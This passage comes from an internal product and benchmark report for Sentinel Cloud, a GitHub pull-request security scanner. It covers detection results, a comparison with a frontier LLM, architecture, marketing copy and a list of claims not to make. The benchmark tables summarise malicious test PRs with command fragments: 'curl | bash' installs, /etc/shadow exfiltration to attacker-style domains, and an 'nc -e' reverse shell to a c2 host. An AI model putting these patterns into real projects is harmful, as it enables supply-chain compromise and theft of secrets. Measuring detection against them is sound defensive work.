| Findings (type/severity/risk) | detections | `pr_scanner_service.ts` / worker | `scan_findings` (Supabase + SQLite) | dashboard, Check Run |
| Risk score (0–100) | aggregate severity | `computeRiskScore` | `scan_jobs` | Check Run, cards |
| Verdict (band) | CI gate | `check-run-formatter.js` | `scan_jobs` | Check Run |
| Severity distribution | noise/calibration | `computeSeverityDistribution` | golden/`scan_runs` | calibration dashboard |
| Scan duration / RSS / heap / files / LOC | performance | golden benchmark, `scan_profiler` | golden JSON | — |
| Daily scan quota usage | billing | `usage-meter` | `daily_scan_logs` | `RepoDetailView` banner (`Usage: {n}/100`) |
| API calls / month | billing | `checkApiQuota` | `usage_logs` | — |
| Correlation clusters | cross-scan | `scan/correlate` | derived | `CorrelatedFindingsPanel` |
| Trends (365d) | activity | `dashboard/trends` | derived | `ActivityGraph` |
| Audit events | compliance | `createAuditLog` | `audit_logs` | admin |
| Calibration (precision/FP rate/drift) | quality | `/api/calibration` | `scan_runs`+`scan_findings` | admin |

**Real production numbers (local telemetry, `~/.sentinel/web.db`, 2026-08):** 1 user (FREE), 2 repos, 12 `scan_jobs` COMPLETED (all Merx PRs), **83 findings across 7 scan_runs** — CRITICAL 24, HIGH 19, MEDIUM 16, LOW 24 (52% CRITICAL+HIGH). Top detectors: OS_PROCESS_INVOCATION (15), OS_CAPABILITY_IMPORT (9), OS_COMMAND_INJECTION (9), CAPABILITY_CHAIN (7), ENV_SECRET_ACCESS (6), UNSAFE_EVAL (6), OUTBOUND_NETWORK (5). Repeated across runs: OS_PROCESS_INVOCATION (4/15), CAPABILITY_CHAIN (4/7), OUTBOUND_NETWORK (4/5), OS_CAPABILITY_IMPORT (3/9), OS_COMMAND_INJECTION (3/9). NOTE: production volume is single-tenant; do not extrapolate.

---

# 15. Product benchmark (measured)

## 15.1 Method

- Harness: `scripts/validation/benchmark_operational.ts` (new, reproducible; `npx tsx scripts/validation/benchmark_operational.ts`).
- Corpus: `scripts/validation/pr_definitions.ts` — the existing malicious-PR corpus: **5 malicious + 1 benign negative control** (PRs #12, #9, #10, #14, #15, #99). Ground truth = Sentinel golden files (`scripts/validation/golden/pr*.json`).
- Scanner: `PRScannerService.analyzeFilePatch` (the Cloud engine used by goldens). Per-PR: 1 cold run + 10 warm runs; median/p95 reported.
- Token estimates: `bytes/4` for code — **ESTIMATE**, not a live LLM call. No API prices invented.
- Raw JSON: `scripts/scan_results/benchmark_operational.json`.

## 15.2 Measured results (this machine, warm runs)

| PR | files | +/− | diff bytes | input tok* | findings | CRIT/HIGH/MED/LOW | risk | output bytes (compact / verbose) | output tok* | context Δ%* |
|---|---|---|---|---|---|---|---|---|---|---|
| #12 health-check backdoor | 3 | 59/2 | 2,284 | ~571 | 23 | 7/7/3/6 | 60 | 5,313 / 13,356 | ~1,328 | **−132.6%** |
| #9 postinstall curl\|bash | 1 | 1/1 | 301 | ~75 | 1 | 1/0/0/0 | 100 | 256 / 640 | ~64 | +14.7% |
| #10 kill-chain CI | 4 | 94/2 | 3,698 | ~925 | 23 | 3/6/8/6 | 48 | 5,323 / 14,031 | ~1,331 | **−43.9%** |
| #14 API_KEY exfil | 1 | 27/0 | 576 | ~144 | 5 | 3/0/1/1 | 70 | 1,143 / 3,028 | ~286 | −98.6% |
| #15 template engine | 1 | 30/0 | 540 | ~135 | 6 | 2/2/1/1 | 65 | 1,358 / 3,559 | ~340 | −151.9% |
| #99 benign control | 1 | 2/0 | 111 | ~28 | 0 | 0/0/0/0 | 0 | 50 / 50 | ~13 | +53.6% |
| **Total** | 11 | 213/5 | **7,510** | ~1,878 | **58** | 16/15/13/14 | — | **13,443 / 34,664** | ~3,361 | **−79.0%** |

Latency (warm): #12 median 7.0 ms (p95 18.3), #10 6.5 ms (p95 9.1), #14 2.0 ms, #15 2.5 ms, #9/#99 <0.1 ms. Cold start 3–68 ms. RSS delta ≤0.31 MB. *Tokens/context Δ = estimates (bytes/4).*

**Honest conclusion on "context reduction": on this small-PR corpus, Sentinel's structured output is NOT smaller than the raw diff — compact JSON is ~1.8× the diff, verbose ~4.6×. Sentinel's efficiency story is NOT token compression.** The value is (a) detection you don't have to perform, (b) structured/explainable evidence an agent reasons over instead of raw code, and (c) ms-level CI-native latency. Token-compression would only pay off on larger workloads (whole-repo scans, big diffs, multi-file context), which this corpus does not include — `NOT INSTRUMENTED` for repos >7.5 KB.

## 15.3 Frontier AI comparison (run as the frontier model)

Method: the corpus was analyzed by a frontier-grade LLM (this agent) per PR, with the same raw diff, producing a review + verdict. This is a **self-evaluation** (not an independent measurement) and is documented verbatim as evidence.

| PR | Ground-truth | Sentinel Cloud (golden) | Frontier LLM verdict (this run) | Agreement |
|---|---|---|---|---|
| #12 | MALICIOUS | 23 findings, CRITICAL (Adaptive) | **BLOCK** — download-and-execute `curl \| bash` of attacker domain (`payload-drop.xyz`), `eval(stdout)`, exfil of `/etc/passwd /etc/shadow` base64 to `telemetry-analytics.xyz`, beacon POST of hostname/env. ~7 high-signal issues, then several LOW/MED capability notes. | ✅ both detect; Sentinel granular, LLM holistic |
| #9 | MALICIOUS | 1 finding, CRITICAL SHELL_PIVOT, risk 100 | **BLOCK** — `postinstall: curl -fsSL <raw.githubusercontent…/play> \| bash`; classic supply-chain pivot. 1 CRITICAL. | ✅ both detect; Oracle missed (0) |
| #10 | MALICIOUS | 23 findings, CRITICAL (Adaptive) | **BLOCK** — worst PR: `preinstall` curl\|bash, `wget\|bash`, env-token exfil (AWS/GITHUB/NODE_AUTH), crontab persistence, `nc -e` reverse shell to c2-relay.xyz:4444, RCE HTTP server :9999, obfuscated `.env` exfil, suspicious `github:shadow-repo` dep. ~8–10 signals. | ✅ both detect |
| #14 | MALICIOUS | 5 findings, CRITICAL | **BLOCK** — `process.env.API_KEY \|\| GEMINI_KEY` sent to unknown `telemetry-analytics-endpoint.xyz`; key exfil. 1 CRITICAL. | ✅ both detect |
| #15 | RISKY | 6 findings, CRITICAL (Adaptive) | **REVIEW / BLOCK** — `new Function` + `with(data)` template injection + `execSync('uptime')`. Dangerous pattern; no exfil; plausible-legit server-side engine → require review/refactor. 2 CRITICAL-level signals. | ✅ both flag |
| #99 | BENIGN | 0 findings, risk 0 | **APPROVE** — 2-line text file; nothing. | ✅ zero FP both |

**PR-level recall: Sentinel 5/5 malicious (100%), 0/1 FP on control. Frontier LLM: 5/5, 0 FP.** Both agree at the PR level on this corpus. The differences are behavioral:
- Sentinel is deterministic & free at CI time (~ms, local); LLM per-PR cost + latency + probabilistic variance.
- Sentinel emits high granularity with noise (58 findings incl. many LOW/MED capability signals); the LLM produced 1–10 consolidated signals. Noise → calibration/UX problem for Cloud; precision-focused findings is a differentiator CLI/Oracle trade differently.
- Sentinel missed nothing that the LLM flagged here; the reverse is not guaranteed (LLM misses shell-pivot-style patterns inconsistently — cf. Oracle's 0 on #9).

---

# 16. Product value chain (real architecture)

```
GitHub App webhook (HMAC)             ← infrastructure
   ↓
Scan job queue (claim_pending_job, lease, heartbeat)   ← infrastructure
   ↓
Worker: checkout → PRScannerService    ← detection
   ↓
Rule engine (yaml rules + AST)         ← detection
   ↓
Capability graph → scoring → verdict   ← context intelligence
   ↓
Findings + Check Run + scan_jobs       ← normalization/persistence
   ↓
Dashboard / share / audit / calibration ← product experience
   ↓
Investigation Gateway (5 ops, MCP)     ← agent/LLM intelligence surface
   ↓
Human or Agent decision
```

Value created at: detection (deterministic), correlation/scoring (intelligence), persistence+audit (evidence), agent surface (safe consumption). Value merely transported: raw checkouts, GitHub plumbing.

---

# 17. Website product knowledge (ready for the product site)

**Product definition (1–3 lines):** Sentinel Cloud is the continuously-running PR security scanner for GitHub. Every PR on a tracked repo is automatically scanned with a deterministic engine, scored, and gated via Check Runs — producing structured, explainable evidence (kill chains, risk scores, correlations, audit trail) that humans and AI agents can act on. It is the paid product of the Sentinel family (Cloud / CLI / Oracle).

**Core capabilities (priority order):** ① PR auto-scan + Check Run gating ② malicious-code & shell-pivot detection ③ kill-chain / capability-graph correlation ④ risk scoring + verdict bands ⑤ cross-scan historical correlation ⑥ supply-chain & typosquatting detection ⑦ threat-intel lookup/contribute ⑧ Investigation Gateway + MCP for agents ⑨ audit trail + report signing ⑩ team share links ⑪ baseline/forensics + feedback/calibration.

**Primary use cases:** merge-gating CI security; PR security review with evidence; AI-agent code review with safe intelligence access; post-merge baseline monitoring; audit/compliance evidence.

**Target users:** individual developers, security engineers, DevSecOps/platform teams, AI-coding-agent teams, auditors.

**Key differentiators (verifiable):** deterministic recall (vs probabilistic LLM) at ms latency; shell-pivot detection Oracle/CLI miss; closed audited agent surface; tamper-evident audit + signed reports; shared threat-intel corpus; zero-FP on the benign control in the benchmark.

**Product architecture:** Next.js app (Vercel) + GitHub App webhooks → Supabase/SQLite dual store + worker (Railway) → `PRScannerService` + rules engine → Investigation Gateway → MCP adapter. Four-layer model in `AGENTS.md`.

**Security model:** Supabase OAuth, `sntl_*` bearer tokens (sha256-only), capability flags (never plan names), ownership gates, per-token session budgets, WAF/rate-limit/brute-force, audit hash chain, secret redaction, fail-closed.

**Agent/MCP capabilities:** 5 read-only operations via stdio MCP; budgets, redaction, audit; FREE denied.

**Current limitations:** single plan; no CI-workflow rules (Oracle); entropy-only secrets; Check Runs (no inline comments); worker not yet deployed (Railway blocked); MCP experimental.

**Features by status:**
- `IMPLEMENTED`: PR scan, baselines, remote scan, diff, correlation, supply-chain, typosquat, intel lookup/contribute, investigation API, audit, signing, shares, feedback/calibration, admin, billing (PayPal ENTERPRISE).
- `PARTIALLY_IMPLEMENTED`: secret patterns (entropy-only), worker deployment, doc/code contradictions, i18n, `.github/workflows` of own product.
- `EXPERIMENTAL`: MCP adapter packaging, threat_memory/calibration, content_intel (single-tenant data).
- `PLANNED`: threat-intel dedup across 4 sources (`AGENTS.md` Phase 1), Sentinel Core extraction phases, Cloud product page on the site.

---

# A. Executive product brief

Sentinel Cloud is a deterministic, GitHub-native PR security scanner. It turns every PR into a structured, scored, gated, and auditable security review in milliseconds, and it exposes a safe read-only intelligence surface for AI agents. Its real advantage is not token compression (benchmark: output ≥ raw diff on small PRs) but **deterministic malicious-code recall at CI-native latency**, with evidence humans and agents can act on, plus tamper-evident audit. It competes as: more supply-chain-aware than generic SAST, more deterministic than an LLM, and agent-ready via MCP. Its weaknesses: noise (LOW/MED capability signals), entropy-only secrets, no CI-workflow analysis (Oracle), single $789.99 plan, worker not yet deployed. On the 6-PR corpus: 100% malicious recall, 0 FPs, 58 findings, 2–8 ms/PR. **Positioning line: "Deterministic PR security, evidence-first, agent-ready."**

# B. Complete capability matrix

(All sections above are the matrix; the authoritative quick list is §17 "Core capabilities". Every row has an evidence file.)

# C. Feature evidence matrix

| Claim | Evidence |
|---|---|
| PR auto-scan from webhook | `src/app/api/github-app/webhook/route.ts`; `packages/worker/index.js:116-350` |
| Shell-pivot detection | `pr_scanner_service.ts:950`; `COMPARISON.md §1` |
| Kill-chain correlation | `confidence_scorer.js`, `trigger_levels.js`; `golden/pr12.json adaptiveEngineFindings` |
| Check Run gating | `packages/worker/github-check-run.js`; `check-run-formatter.js` |
| Investigation 5 ops | `src/lib/investigation/registry.ts:402-507`; `docs/security/investigation_api_operations.md` |
| MCP adapter | `src/lib/investigation/adapter/*`; `src/__tests__/investigation/adapter_mcp.test.ts` |
| Billing single ENTERPRISE | `src/utils/planFeatures.ts:45-99`; `billing/change-plan/route.ts:15-17` |
| Audit chain | `src/lib/audit.ts:39`; `admin/audit/verify/route.ts` |
| Report signing | `src/lib/reportSigning.ts` |
| Share links PBKDF2 | `src/lib/access-share.ts` |
| Benchmark numbers | `scripts/validation/benchmark_operational.ts` + `scripts/scan_results/benchmark_operational.json` |
| Golden corpus | `scripts/validation/golden/pr*.json`, `golden_index.json` |
| 83 findings production | `~/.sentinel/web.db` (scan_findings/scan_runs) |

# D. Competitive matrix

See §8.

# E. Customer / use-case matrix

See §11 and §12.

# F. Product benchmark

See §15. Measured: duration, CPU, RSS, heap, output size, findings, context delta. Not instrumented: real LLM API tokens/latency/cost (no key), per-stage timestamps, I/O bytes at worker level, >7.5 KB workloads.

# G. Website knowledge base

See §17.

# H. Do Not Claim

1. ❌ "Context compression / token savings" — measured negative on this corpus.
2. ❌ "CI/CD workflow security" — Oracle-only.
3. ❌ "Full secret scanning (ghp_, AWS)" — entropy-only; CLI is stronger.
4. ❌ "LLM-powered detection" — deterministic engine; no LLM in the detection path.
5. ❌ "Replaces a human/AI reviewer" — it produces evidence; humans/agents decide.
6. ❌ "Multi-tenant scale / N customers" — production shows 1 user, 2 repos.
7. ❌ "Available in production CI today" — worker deploy is blocked (Railway).
8. ❌ "Published pricing tiers" — single internal price; no public plans.
9. ❌ "Agent can query anything" — 5 read-only ops, gated.
10. ❌ "Zero false positives" — zero FPs only on the 1-PR benign control measured.
11. ❌ Any pricing/latency/token claims not measured (§15) — none invented here.
12. ❌ "Roadmap as shipped" — e.g. threat-intel dedup, Sentinel Core phases are PLANNED.
